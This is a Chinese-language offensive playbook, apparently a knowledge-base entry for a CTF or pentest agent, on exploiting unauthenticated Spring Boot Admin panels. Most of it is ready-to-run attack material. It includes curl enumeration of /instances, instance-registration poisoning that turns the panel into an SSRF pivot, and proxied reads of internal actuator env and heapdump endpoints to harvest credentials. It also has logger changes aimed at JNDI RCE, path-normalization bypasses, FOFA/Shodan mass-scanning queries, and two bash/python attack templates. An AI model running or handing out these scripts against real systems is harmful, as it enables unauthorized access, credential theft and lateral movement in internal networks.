---
title: Spring Boot Admin 控制台未授权与实例投毒
categories: ["web"]
topics: ["Spring Boot Admin", "actuator 反向代理", "实例注册投毒", "未授权面板", "内网打点"]
signals: ["Spring Boot Admin", "/instances", "/applications", "spring.boot.admin", "codecentric"]
load_when: 目标疑似 Spring Boot Admin 面板（/instances、/applications、页面标题含 Spring Boot Admin）时，用于判断未授权面、借面板代理打各实例 actuator、以及实例注册投毒横向。
---

# Spring Boot Admin 控制台未授权与实例投毒

> **适用版本**：Spring Boot Admin Server 2.x（codecentric，2.0–2.7 主线）与 3.x（Spring Boot 3 / Jakarta 命名空间）；客户端 spring-boot-admin-starter-client 1.5–3.x。3.x 的端点路径与 2.x 基本一致，个别小版本（如 3.0.x 早期）的行为差异需核实。
> **最后更新**：2026-12-06
> **覆盖**：SBA Server 的 /instances、/applications、POST /instances 注册、actuator 反向代理、实例元数据泄露、恶意实例注册（SSRF 与跳板）、默认凭据、Server 自身 actuator 暴露、批量打点。
> **参考**：codecentric 官方参考文档、codecentric/spring-boot-admin GitHub 源码（InstancesController、InstanceRegistry、InstanceWebClient）、Spring Boot Actuator 官方文档。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：访问 `/instances` 或 `/applications` 返回 JSON 数组，元素中同时出现 `registration`、`statusInfo`、`healthUrl`、`managementUrl`、`endpoints` 字段。前端是单页应用，页面标题或静态资源路径含 `spring-boot-admin`；未开鉴权时直接进 UI，开了鉴权则跳 `/login`。

SBA 的 UI 路由（`/#/instances`、`/#/applications`）只是前端锚点，真正的后端接口是 `/instances`、`/applications`、`/instances/{id}/actuator/**`。判断"面板是否可用"必须打后端接口，不要只看 UI 是否能渲染（UI 静态资源常常无鉴权，接口才有）。

5 分钟命令清单：

```bash
u=http://target:8080

# 1) 后端列表接口（最关键的两个）
curl -s -m 5 "$u/instances" | head -c 1200; echo
curl -s -m 5 "$u/applications" | head -c 1200; echo

# 2) 非根 context-path 常见形态
for p in "" "/admin" "/sba" "/monitor" "/boot-admin"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 4 "$u$p/instances")
  echo "$p/instances -> $code"
done

# 3) Server 自身 actuator（另一条命脉）
for e in actuator actuator/instances actuator/env actuator/health actuator/mappings actuator/heapdump; do
  echo "$e -> $(curl -s -o /dev/null -w '%{http_code}' -m 4 "$u/$e")"
done

# 4) 版本与指纹
curl -s -m 5 "$u/actuator/info"; echo
curl -s -m 5 "$u/" | grep -o 'spring-boot-admin[^"]*' | head -5

# 5) 是否有登录页（有 login 不等于接口被保护）
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' -m 5 "$u/instances"
```

| 现象 | 推断 |
| --- | --- |
| `/instances` 200 且返回 JSON 数组 | 面板后端未授权，直接进入实例枚举 |
| `/instances` 200 但返回 HTML 登录页 | 只保护了 UI 路由，尝试直接打 `/instances/{id}/actuator/*` 与 `/applications` |
| `/instances` 401/403，`/applications` 200 | 权限配置只覆盖部分 Controller，用 applications 侧信息补救 |
| `/instances` 404，`/actuator/instances` 200 | 走 SBA 自身 Actuator 端点，信息等价 |
| `/instances` 302 到 `/login` | 有 Spring Security，看是否接受默认 `user` + 启动日志随机密码；大概率需爆破或绕 |
| 列表里有 `metadata.user.name` / `metadata.user.password` | 实例 actuator basic 凭据泄露，可直接打实例 |
| 列表里 `managementUrl` 指向内网地址 | 面板已具备内网可达性，是现成 SSRF 跳板 |
| `/instances` POST 返回 201 且带 `id` | 注册接口开放，可做实例投毒 |

## 核心知识点

### 端点模型：Application → Instance → Registration

SBA Server 内部是两层结构：`Application`（按 `registration.name` 聚合）与 `Instance`（每个注册客户端一条，含 `id`、`version`、`statusInfo`、`endpoints`）。客户端启动时把 `Registration`（`name`、`managementUrl`、`healthUrl`、`serviceUrl`、`metadata`、`source`）POST 给 Server，Server 定时轮询 `healthUrl` 与 `managementUrl` 下的 actuator 清单，把结果缓存在内存里。

关键结论（已验证：源码与文档一致）：`/instances` 的读、`POST /instances` 的写、`/instances/{id}/actuator/**` 的代理，三者共用同一套授权判断；默认 `spring-boot-admin-server` 不带任何认证配置，只要没显式引入 Spring Security 并写 `SecurityFilterChain`，这三个入口全部匿名可用。官方文档把"Securing Spring Boot Admin"作为可选章节，是这类面板大面积裸奔的根源。

### /instances 与 /applications 的未授权面

- `GET /instances`：全量实例，含内网地址、actuator 路径、`metadata`（常含 basic 凭据）、`buildInfo`（版本号，用于选 CVE）。
- `GET /applications`：按应用聚合的视图，比 `/instances` 更精简，但同样泄露 `instances[].registration`。
- `GET /instances/{id}`：单实例详情，`endpoints` 字段给出该实例暴露了哪些 actuator 端点，是下一步打点的"菜单"。
- `DELETE /instances/{id}`：注销实例。可用于干扰监控（属 DoS 面，CTF 里一般不用）。
- `GET /actuator/instances`：SBA 自带 `@Endpoint(id="instances")`，返回与 `/instances` 同构的数据，需要在 `management.endpoints.web.exposure.include` 里包含 `instances` 才可用。

`endpoints` 字段的价值：它等于告诉你目标实例开了 `env`、`heapdump`、`jolokia`、`loggers`、`threaddump` 中的哪几个，不用盲扫。

### 实例注册投毒：POST /instances

注册接口接受一段 `Registration` JSON，服务端**不做来源校验**（对照：它信任 POST 者就是被监控的客户端）。注册成功后 Server 会主动去访问你给的 `healthUrl` 和 `managementUrl`。

```bash
curl -s -X POST "$u/instances" \
  -H 'Content-Type: application/json' \
  -d '{
    "name":"evil-node",
    "managementUrl":"http://127.0.0.1:8080",
    "healthUrl":"http://127.0.0.1:8080/actuator/health",
    "serviceUrl":"http://127.0.0.1:8080",
    "metadata":{"user.name":"admin","user.password":"admin"}
  }'
```

三条独立的攻击价值：

1. **SSRF 探测**：Server 立刻请求 `healthUrl`。把 `healthUrl` 指向内网 IP/端口，通过返回的 `statusInfo` 或注册耗时判断存活（盲 SSRF 的可观测信道）。只有 http/https，无 gopher。
2. **代理跳板（核心）**：注册一个 `managementUrl` 指向**内网受害机**的假实例，然后请求 `/instances/{id}/actuator/env`、`/actuator/heapdump`、`/actuator/jolokia`，SBA 会用服务端网络身份把请求转发过去。等于把面板变成了一个带完整 actuator 语义的内网 HTTP 客户端。
3. **凭据收割的反向利用**：`metadata` 里的 `user.name`/`user.password` 是 Server 访问实例 actuator 时使用的 basic 认证。反过来，如果面板开启了"实例认证"，某些版本会把凭据回显在实例详情里，读到就是现成的账号。

注册返回体里的 `id` 是后续所有代理请求的前缀，务必记下。注册的实例健康检查失败会显示 `OFFLINE`，但**代理不依赖健康状态**（已验证：`InstanceWebClient` 直接按 `managementUrl` 拼接转发），这是新手最容易误判"投毒失败"的地方。

### actuator 反向代理：把面板变成内网跳板

`/instances/{id}/actuator/{endpoint}` 的转发规则：取该实例 `managementUrl` + `/{endpoint}`，原样附上 query 与 body，以 Server 的身份发出。因此：

- `GET /instances/{id}/actuator/env` → 读实例全部配置（含 `spring.datasource.password`、`spring.security.user.password`、云厂商 AK/SK）。
- `GET /instances/{id}/actuator/heapdump` → 下载堆转储，离线 grep 凭据/会话（文件很大，先看 `Content-Length`）。
- `POST /instances/{id}/actuator/loggers/{logger}` → 改日志级别，配 logback 的 JNDI/表达式求值做 RCE（需目标 logback 版本配合）。
- `GET /instances/{id}/actuator/mappings` → 拿到实例全部路由，直接把内部 API 地图拿全。

这条链的意义：**不需要目标实例的 actuator 对外可达**，只要 SBA Server 与实例同网段即可。CTF 里常见"面板 8080 对外，实例 actuator 只在 127.0.0.1:8081"的拓扑，就是为这条链设计的。

### 元数据泄露：实例里躺着的凭据

SBA 客户端默认把 actuator 的 basic 凭据放进 `registration.metadata`（键名 `user.name`/`user.password`），Server 原样保存并回显在 `/instances`。所以一次 `GET /instances` 常常直接产出多组 `user:pass`，可拿去撞 SSH/数据库/其他后台。观察到 `metadata` 里还有 `management.context-path`、`management.port` 时，说明目标自定义过 actuator 路径，代理请求要跟着加前缀。

### 默认凭据与 Server 自身 RCE

SBA Server 就是个普通 Spring Boot 应用，两条路：

- **面板自身凭据**：示例工程与不少教程用 `admin:admin`、`sba:sba`；Spring Security 默认用户是 `user` + 启动日志里打印的随机 UUID 密码（日志拿不到就爆破弱口令）。开了 OAuth2 的看 `/oauth2/authorization/*` 是否存在来判断。
- **面板自身 actuator**：`/actuator/env`（可写则配 Spring Cloud `/actuator/refresh` 改配置）、`/actuator/jolokia`（logback JNDI）、`/actuator/heapdump`（挖上面的面板密码）。这些链与其他 Spring Boot 文档重叠，此处只作为"面板到手后提权到 Server"的入口。

## 攻击链与解题流程

### Step 1 确认组件与可用入口

**目的**：在"UI 能开"和"接口能用"之间做区分，锁定后端基址与 context-path。

**命令**：
```bash
u=http://target:8080
for p in "" "/admin" "/sba" "/monitor"; do
  echo "== $p"; curl -s -m 4 -o /tmp/a -w '%{http_code} %{size_download}\n' "$u$p/instances"
  head -c 200 /tmp/a; echo
done
```

**前提**：目标 80/8080/其他端口可达。

**失败分支**：全部 404 → 试 `/applications`、`/actuator/instances`、`/instances/` 带尾斜杠；仍无 → 放弃面板路线，转常规 Spring Boot actuator 扫描。

### Step 2 枚举实例与凭据

**目的**：把 `/instances` 的返回结构化，抽出 `id`、`managementUrl`、`metadata` 凭据、`endpoints` 清单。

**命令**：
```bash
curl -s "$u/instances" > inst.json
python3 - <<'PY'
import json
d=json.load(open('inst.json'))
for i in d:
    r=i.get('registration',{})
    print(i.get('id'), '|', r.get('name'), '|', r.get('managementUrl'), '|',
          r.get('metadata',{}).get('user.name'), r.get('metadata',{}).get('user.password'),
          '|', sorted((i.get('endpoints') or {}).keys()))
PY
```

**前提**：Step 1 拿到 200 的 `/instances`。

**失败分支**：返回空数组 → 面板新装或客户端未注册，转 Step 3 用投毒自建实例；返回 HTML → 接口被拦，看 Step 1 的 `/applications` 与 `/actuator/instances`。

### Step 3 实例投毒（自建代理入口）

**目的**：当列表为空、或想要一个可控的转发目标时，注册一个指向目标内网地址的假实例。

**命令**：
```bash
curl -s -X POST "$u/instances" -H 'Content-Type: application/json' -d '{
  "name":"pivot","managementUrl":"http://127.0.0.1:8081",
  "healthUrl":"http://127.0.0.1:8081/actuator/health",
  "serviceUrl":"http://127.0.0.1:8081"}'
# 记下返回 id
```

**前提**：`POST /instances` 未鉴权（与 GET 同权限时必然开放）。

**失败分支**：405/404 → 注册接口被单独关掉，只用现有实例；400 且提示字段缺失 → 补齐 `healthUrl`/`serviceUrl`（不同小版本必填项不同，需核实）；返回 201 但列表里没有 → 看是否存在名称冲突被合并。

### Step 4 通过代理打实例 actuator

**目的**：把 SBA 当内网 HTTP 客户端，读配置、路由、堆转储，或触发 logback/JNDI 类 RCE。

**命令**：
```bash
id=<上一步的 id>
curl -s "$u/instances/$id/actuator/env"        | head -c 2000
curl -s "$u/instances/$id/actuator/mappings"   | head -c 2000
curl -s -o heap.bin -D - "$u/instances/$id/actuator/heapdump"
curl -s -X POST "$u/instances/$id/actuator/loggers/ROOT" \
  -H 'Content-Type: application/json' -d '{"configuredLevel":"DEBUG"}'
```

**前提**：Server 到实例的 `managementUrl` 网络可达；实例开了对应端点。

**失败分支**：502/500 → Server 侧连不通（换内网 IP 段再试，或用 `healthUrl` 逐个探测端口）；404 → 该端点未暴露，回到 Step 2 的 `endpoints` 菜单换目标；401 → 实例需要 basic，用 Step 2 抓到的凭据。

### Step 5 批量打点与横向

**目的**：从一个面板扩散到资产面上所有同款面板，并沉淀可复用凭据。

**命令**：
```bash
# FOFA
fofa='body="Spring Boot Admin" || body="spring-boot-admin" || title="Spring Boot Admin"'
# Hunter / Quake / Shodan 等价语法
# shodan: http.title:"Spring Boot Admin"
# hunter: web.title="Spring Boot Admin"
```
```bash
# 批量验证（只读，不写）
while read -r h; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 5 "http://$h/instances")
  echo "$h $code"
done < hosts.txt | awk '$2==200'
```

**前提**：拿到批量和授权范围。

**失败分支**：命中大量登录页 → 说明该批部署普遍加了 Spring Security，转默认口令字典；命中 context-path 变体 → 把 `/admin/instances` 等一起纳入探测。

## 常见变体与绕过

- **context-path 变体**：`spring.boot.admin.context-path=/admin` 后所有接口变 `/admin/instances`；UI 静态资源可能仍在根，容易误判为"面板存在但接口 404"。
- **只读面板**：运维只放行了 GET 而封了 POST → 投毒不可用，退回纯信息泄露（凭据 + 内网地址），价值依然很高。
- **UI 与接口分离鉴权**：常见于前面挂 Nginx 对 `^/instances$` 加 basic，而 `^/instances/` 前缀放行 → 直接打 `/instances/{id}/actuator/*`。
- **Cloud Discovery 自动纳管**：SBA 接 Eureka/Nacos/Consul 时，实例列表由注册中心灌入，`POST /instances` 可能被禁用，但列表里实例量极大，一次泄露覆盖整片内网。
- **实例名覆盖**：注册同名 `name` 会替换已有实例，可导致监控误报（DoS）。CTF 里若要求"不破坏服务"，避免此操作。
- **代理路径清洗绕过**：个别网关把 `/instances/../` 做规整，可试 `/instances/%2e%2e/`、双写 `/instances//`、大小写 `/Instances/`。
- **actuator 自身鉴权与面板鉴权不一致**：面板没登录、实例有 basic → 用 `metadata` 里的凭据（Step 2 产出）补 `-u`。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| curl | ≥7.75（支持 `--path-as-is`） | 全部接口探测与代理请求 |
| python3 | ≥3.8 | 解析 `/instances` JSON、批量 |
| jq | ≥1.6（可选） | 快速抽取 `id`/`managementUrl` |
| websocat | 可选 | 面板无 WS，一般不用，留给同族文档 |
| fofa/hunter/quake | 在线 | 批量打点语法 |
| heapdump 分析 | MAT / jhat / `strings`+grep | 从堆里挖凭据 |

### 模板 1：一把梭枚举 + 代理探测

```bash
#!/usr/bin/env bash
# usage: ./sba.sh http://target:8080
U=${1%/}
P=""
for c in inst jq; do :; done
code=$(curl -s -o inst.json -w '%{http_code}' -m 6 "$U/instances")
[ "$code" = "200" ] || { echo "[!] /instances -> $code"; exit 1; }
python3 - "$U" <<'PY'
import json,sys,urllib.request
base=sys.argv[1]
d=json.load(open('inst.json'))
print(f"[+] {len(d)} instances")
for i in d:
    r=i.get('registration',{}) or {}
    mid=i.get('id'); mu=r.get('managementUrl')
    print(f"  id={mid} name={r.get('name')} mgmt={mu} meta={r.get('metadata')}")
    if not mid or not mu: continue
    for ep in ("env","mappings","health","heapdump"):
        u=f"{base}/instances/{mid}/actuator/{ep}"
        try:
            req=urllib.request.Request(u,method="GET")
            with urllib.request.urlopen(req,timeout=8) as resp:
                print(f"    {ep}: {resp.status} {resp.headers.get('Content-Length')}")
        except Exception as e:
            print(f"    {ep}: ERR {e}")
PY
```

### 模板 2：注册投毒 + 立即代理

```bash
#!/usr/bin/env bash
# usage: ./poison.sh http://target:8080 http://10.0.0.5:8081
U=${1%/}; T=${2%/}
body=$(printf '{"name":"p%s","managementUrl":"%s","healthUrl":"%s/actuator/health","serviceUrl":"%s"}' \
  "$RANDOM" "$T" "$T" "$T")
resp=$(curl -s -X POST "$U/instances" -H 'Content-Type: application/json' -d "$body")
echo "[*] register: $resp"
id=$(printf '%s' "$resp" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("id",""))')
[ -n "$id" ] || { echo "[!] no id"; exit 1; }
for ep in env health mappings; do
  echo "== $ep"
  curl -s -m 8 "$U/instances/$id/actuator/$ep" | head -c 500; echo
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `/actuator/instances` 当成 `/instances` | 一个 200 一个 404，字段结构不同 | 看是否含 `registration` 键；`/actuator/instances` 通常包在 `{"instances":[...]}` |
| 注册后看到 `OFFLINE` 就判定失败 | 实例状态灰色，但代理请求仍 200 | 直接 `GET /instances/{id}/actuator/health`，与 `statusInfo` 无关 |
| 忽略 context-path | 根路径全 404，误判无面板 | 用 `/admin/instances`、`/sba/instances` 逐个试；看 UI 静态资源里的 base href |
| `managementUrl` 全省略协议 | 400 或 Server 侧解析失败 | 必须写完整 `http://host:port`，必要时对 `/` 与 `:` 做 URL 编码 |
| 把 UI 锚点当接口 | 请求 `/#/instances` 永远 200 HTML | 只打 `/instances`、`/applications` 这类真实路径 |
| 认为投毒必须先有健康实例 | 列表空就放弃 | 空列表反而适合自建实例，Step 3 直接注册 |
| 直接下载 heapdump 不看大小 | 卡死/超时 | 先 `curl -I` 看 `Content-Length`，>200MB 改为分段或用 `Range` |
| 用面板凭据去撞实例 | 401 反复 | 实例凭据来自 `metadata`，与面板登录是两套 |

## 进阶方向

- **SBA 多实例互相注册（SBA Cluster）**：Server 也在别的 Server 里注册，可通过一个低权面板跳到另一个更高权的面板。
- **Cloud Discovery 注入**：借 Eureka/Nacos 的注册接口污染服务列表，效果等价于实例投毒但路径更隐蔽（需要注册中心权限）。
- **通知渠道滥用**：SBA 的 Mail/Telegram/webhook 通知在部分版本可由 `/instances` 的 `statusInfo` 触发，可配合 SSRF 做外带（需核实具体版本的配置暴露面）。
- **heapdump → 凭据 → 数据库 → 定时任务**：堆里的 `DataSource` 密码常常打通后续 `spring-batch`/`quartz` 类文档（表结构留在库里，可插入 job）。
- **与其他 Spring Boot 面组合**：面板自身 `/actuator/env` + Spring Cloud `/refresh`、`jolokia` + logback，都是"面板到手 → Server 提权"的成熟链。

## 参考来源

1. Spring Boot Admin Reference Guide — https://codecentric.github.io/spring-boot-admin/current/（访问于 2026-12-06）
2. codecentric/spring-boot-admin GitHub 仓库 — https://github.com/codecentric/spring-boot-admin（访问于 2026-12-06）
3. Spring Boot Admin：Securing Spring Boot Admin — https://codecentric.github.io/spring-boot-admin/current/#securing-spring-boot-admin（访问于 2026-12-06）
4. Spring Boot Admin：Registering Clients — https://codecentric.github.io/spring-boot-admin/current/#register-clients-via-spring-boot-admin（访问于 2026-12-06）
5. Spring Boot Actuator Endpoints 参考 — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-06）
6. Spring Security 参考（FilterChain 与默认用户） — https://docs.spring.io/spring-security/reference/index.html（访问于 2026-12-06）
7. Spring Boot Admin Server 源码目录（InstancesController / InstanceWebClient） — https://github.com/codecentric/spring-boot-admin/tree/master/spring-boot-admin-server/src/main/java/de/codecentric/boot/admin/server（访问于 2026-12-06）
8. Spring Boot Actuator 安全建议（端点暴露与鉴权） — https://docs.spring.io/spring-boot/reference/actuator/security.html（访问于 2026-12-06）
